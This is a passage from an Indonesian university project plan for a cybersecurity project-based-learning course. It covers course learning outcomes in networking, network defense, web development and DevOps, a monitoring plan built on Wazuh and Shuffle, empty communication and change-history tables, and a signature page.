8. Mahasiswa dapat menyusun runbook respons insiden sesuai daur hidup IR dan menjalankan minimal satu respons otomatis atau semiotomatis.

### 10.2 Interkoneksi Jaringan (RKS302)

**Capaian Pembelajaran:** Mahasiswa dapat menjelaskan dan menerapkan konsep jaringan komputer tingkat lanjut mencakup switching dan keamanannya, konfigurasi VLAN dan inter-VLAN routing, routing dinamik, kontrol keamanan jaringan (ACL dan NAT), pembangunan WLAN yang aman, serta analisis kualitas layanan dan performa jaringan, untuk menghasilkan jaringan komputer yang baik dan aman bagi perusahaan skala menengah hingga besar.

**Capaian Pembelajaran Mata Kuliah:**

1. Mahasiswa mampu menjelaskan konsep switching dan mekanisme keamanan pada tingkat switch.
2. Mahasiswa mampu mengonfigurasi VLAN dan routing antar-VLAN (inter-VLAN routing) beserta teknologi pendukungnya.
3. Mahasiswa mampu mengonfigurasi protokol routing dinamis.
4. Mahasiswa mampu mengonfigurasi kontrol keamanan jaringan, termasuk Access Control List (ACL) dan Network Address Translation (NAT).
5. Mahasiswa mampu membangun dan mengamankan jaringan LAN nirkabel (Wireless LAN/WLAN).
6. Mahasiswa mampu menganalisis kualitas layanan jaringan (Quality of Service/QoS) dan metrik kinerja jaringan.

### 10.3 Dasar Pertahanan Jaringan (RKS303)

**Capaian Pembelajaran:** Mahasiswa mampu memahami, menerapkan, dan mengelola prinsip dasar pertahanan jaringan melalui penerapan defense-in-depth, mekanisme identifikasi, autentikasi, dan otorisasi, pengamanan perimeter dan endpoint, pengamanan jaringan nirkabel, pemantauan lalu lintas jaringan, serta penerapan backup dan troubleshooting untuk mendukung keamanan dan keberlangsungan infrastruktur jaringan.

**Capaian Pembelajaran Mata Kuliah:**

1. Mahasiswa mampu menjelaskan dasar-dasar keamanan jaringan, model Defense-in-Depth, serta peran network defender dalam menjaga keamanan jaringan.
2. Mahasiswa mampu menjelaskan mekanisme identifikasi, autentikasi, dan otorisasi yang digunakan dalam lingkungan jaringan.
3. Mahasiswa mampu mengonfigurasi kontrol keamanan jaringan yang meliputi aspek administratif, fisik, dan teknis sesuai dengan kebutuhan dan konteks organisasi.
4. Mahasiswa mampu mengimplementasikan pertahanan perimeter jaringan, termasuk firewall, IDS/IPS, honeypot, dan proxy server.
5. Mahasiswa mampu menerapkan kontrol keamanan endpoint pada berbagai perangkat, termasuk Windows, Linux, perangkat mobile, dan IoT.
6. Mahasiswa mampu mengonfigurasi dan melakukan hardening pada jaringan nirkabel untuk melindunginya dari berbagai vektor serangan umum.
7. Mahasiswa mampu melakukan pemantauan lalu lintas jaringan serta menganalisis signature/pola trafik untuk mengidentifikasi aktivitas atau perilaku yang tidak normal.
8. Mahasiswa mampu menjelaskan prosedur pencadangan data (backup), retensi data, dan troubleshooting jaringan yang mendukung keberlangsungan dan ketahanan sistem pertahanan jaringan.

### 10.4 Dasar-Dasar Web (RKS304)

**Capaian Pembelajaran:** Mahasiswa mampu membangun aplikasi web secara end-to-end, mulai dari antarmuka frontend yang digunakan oleh pengguna hingga memahami mekanisme komunikasi antara browser dan server. Mahasiswa juga mampu mengembangkan kompetensi dalam logika sisi server, pengelolaan data berbasis basis data, paradigma pemrograman terstruktur, serta prinsip-prinsip dasar keamanan dalam pengembangan aplikasi web.

**Capaian Pembelajaran Mata Kuliah:**

1. Mahasiswa mampu membangun halaman web yang interaktif dan responsif menggunakan HTML semantik, tata letak CSS modern, serta manipulasi DOM menggunakan JavaScript sisi klien.
2. Mahasiswa mampu menjelaskan arsitektur client-server, protokol HTTP/HTTPS, siklus request-response, serta makna kode status HTTP.
3. Mahasiswa mampu mengembangkan skrip sisi server yang dapat memproses input pengguna serta mengelola session dan cookie.
4. Mahasiswa mampu menerapkan prinsip pemrograman berorientasi objek (Object-Oriented Programming/OOP), termasuk class, object, inheritance, dan polymorphism dalam membangun struktur aplikasi web.
5. Mahasiswa mampu menjelaskan konsep dasar keamanan web dan prinsip secure coding untuk mencegah berbagai kerentanan aplikasi yang umum terjadi.
6. Mahasiswa mampu mengintegrasikan aplikasi web yang aman dengan basis data relasional untuk menyediakan operasi CRUD (Create, Read, Update, Delete) secara kolaboratif sesuai dengan spesifikasi proyek.

### 10.5 Pengembangan dan Operasi Perangkat Lunak (RKS305)

**Capaian Pembelajaran:** Mahasiswa mampu memahami dan menerapkan prinsip dasar DevOps mencakup kolaborasi tim, manajemen konfigurasi, otomasi CI/CD, arsitektur container, keamanan (secure by design), infrastructure by design, serta pemantauan dan evaluasi kinerja sistem.

**Capaian Pembelajaran Mata Kuliah:**

1. Mahasiswa mampu memahami fundamental sistem (OS/Jaringan) dan tanggung jawab dalam tim.
2. Mahasiswa mampu berkolaborasi dalam tim dan manajemen konfigurasi artefak proyek (Git).
3. Mahasiswa mampu mengembangkan skrip otomasi (CI/CD) dan menyusun alur kerja terstruktur.
4. Mahasiswa mampu merancang arsitektur aplikasi kontainer (Docker) dan perkakas pemantauan.
5. Mahasiswa mampu menerapkan prinsip secure by design dan memilih perkakas IaC (Terraform/Ansible).
6. Mahasiswa mampu mengoperasikan pemantauan dan mengevaluasi kinerja sistem via metrik.

### 10.6 Pendidikan Bahasa Indonesia (001RKS)

**Capaian Pembelajaran:** Mahasiswa mampu menyusun karya ilmiah, menulis laporan teknis formal, mendokumentasikan proyek, serta menerapkan etika komunikasi akademik menggunakan Bahasa Indonesia yang baik dan benar.

**Capaian Pembelajaran Mata Kuliah:**

1. Mahasiswa mampu memahami kedudukan dan fungsi Bahasa Indonesia sebagai bahasa nasional dan bahasa negara.
2. Mahasiswa mampu menggunakan Bahasa Indonesia yang baik dan benar, meliputi ejaan, pilihan kata, dan penyusunan kalimat.
3. Mahasiswa mampu menyusun paragraf yang efektif, runtut, padu, dan mudah dipahami.
4. Mahasiswa mampu membaca dan merangkum artikel ilmiah serta sumber referensi secara kritis.
5. Mahasiswa mampu menulis karya akademik, seperti ringkasan, ulasan, dan karya ilmiah.
6. Mahasiswa mampu menyusun surat resmi dan laporan bisnis dengan bahasa yang tepat dan formal.
7. Mahasiswa mampu menyampaikan presentasi secara lisan dengan menggunakan Bahasa Indonesia formal yang baik.

### 10.7 Pendidikan Agama (002RKS)

**Capaian Pembelajaran:** Mahasiswa mampu memahami nilai-nilai etika dan moral dalam kehidupan bermasyarakat serta penerapannya dalam profesi.

**Capaian Pembelajaran Mata Kuliah:**

1. Mahasiswa mampu menerapkan nilai moral dalam aktivitas profesional.
2. Mahasiswa mampu memahami tanggung jawab etika dalam penggunaan teknologi informasi.

## 11. Komunikasi antara manajer proyek dan klien

Tabel komunikasi antara manajer proyek dan klien pada RPP masih kosong. Kolom yang tersedia adalah Fase/Proses, Pertanyaan/Komentar, Jawaban, dan Catatan. Baris terakhir hanya ditandai `...`.

## 12. Monitoring dan evaluasi

Pemantauan dan evaluasi proyek dijalankan secara berkelanjutan melalui tiga lapisan mekanisme:

### Pemantauan harian (dasbor operasional)

Setiap anggota tim memantau kondisi mesin virtual (VM) dan konektivitas jaringan masing-masing. Ketua tim (Yudha) melakukan pengecekan harian pada Wazuh Dashboard dan Shuffle untuk memastikan seluruh Wazuh Agent berstatus Active, serta memantau kesehatan resource (RAM/CPU) pada kelima laptop agar tidak terjadi bottleneck.

### Pelaporan mingguan (logbook)

Setiap anggota wajib mengisi logbook mingguan di sistem SIAP-PBL. Laporan ini tidak hanya mencatat progres pekerjaan yang berhasil, tetapi juga mendokumentasikan kendala teknis (troubleshooting) yang dihadapi, seperti kendala routing Tailscale atau konflik sinkronisasi waktu, beserta solusi yang diambil.

### Evaluasi milestone (tenggat waktu)

Evaluasi menyeluruh dilakukan bersama dosen pembimbing pada setiap akhir fase (M1 hingga M5). Fokus evaluasi adalah memverifikasi ketercapaian indikator kinerja (KPI) yang telah ditetapkan, seperti akurasi deteksi, kecepatan respons otomatis, retensi log, serta kelayakan demonstrasi use case.

## 13. Riwayat perubahan proyek yang akan ditangani

Tabel riwayat perubahan proyek pada RPP masih kosong. Kolom yang tersedia adalah No. Revisi/tanggal, Deskripsi Perubahan, dan Originator. Baris terakhir hanya ditandai `...`.

## Tanda tangan persetujuan

Batam, 21/09/2026.

Nama dan label yang tertulis pada halaman persetujuan:

- Maidel Fani, S.Pd., M.Kom - Klien.
- P3M - nama tidak tertulis.
- SHILAU - nama tidak tertulis.
- Agus Fatulloh, S.T., M.T - Manajer Proyek.
- Ahmad Hamim Thohari, S.S.T., M.T. - Kajur.
- Kajur - nama tidak tertulis.
- KPS - nama tidak tertulis.
- Maidel Fani, S.Pd., M.Kom - KPS.
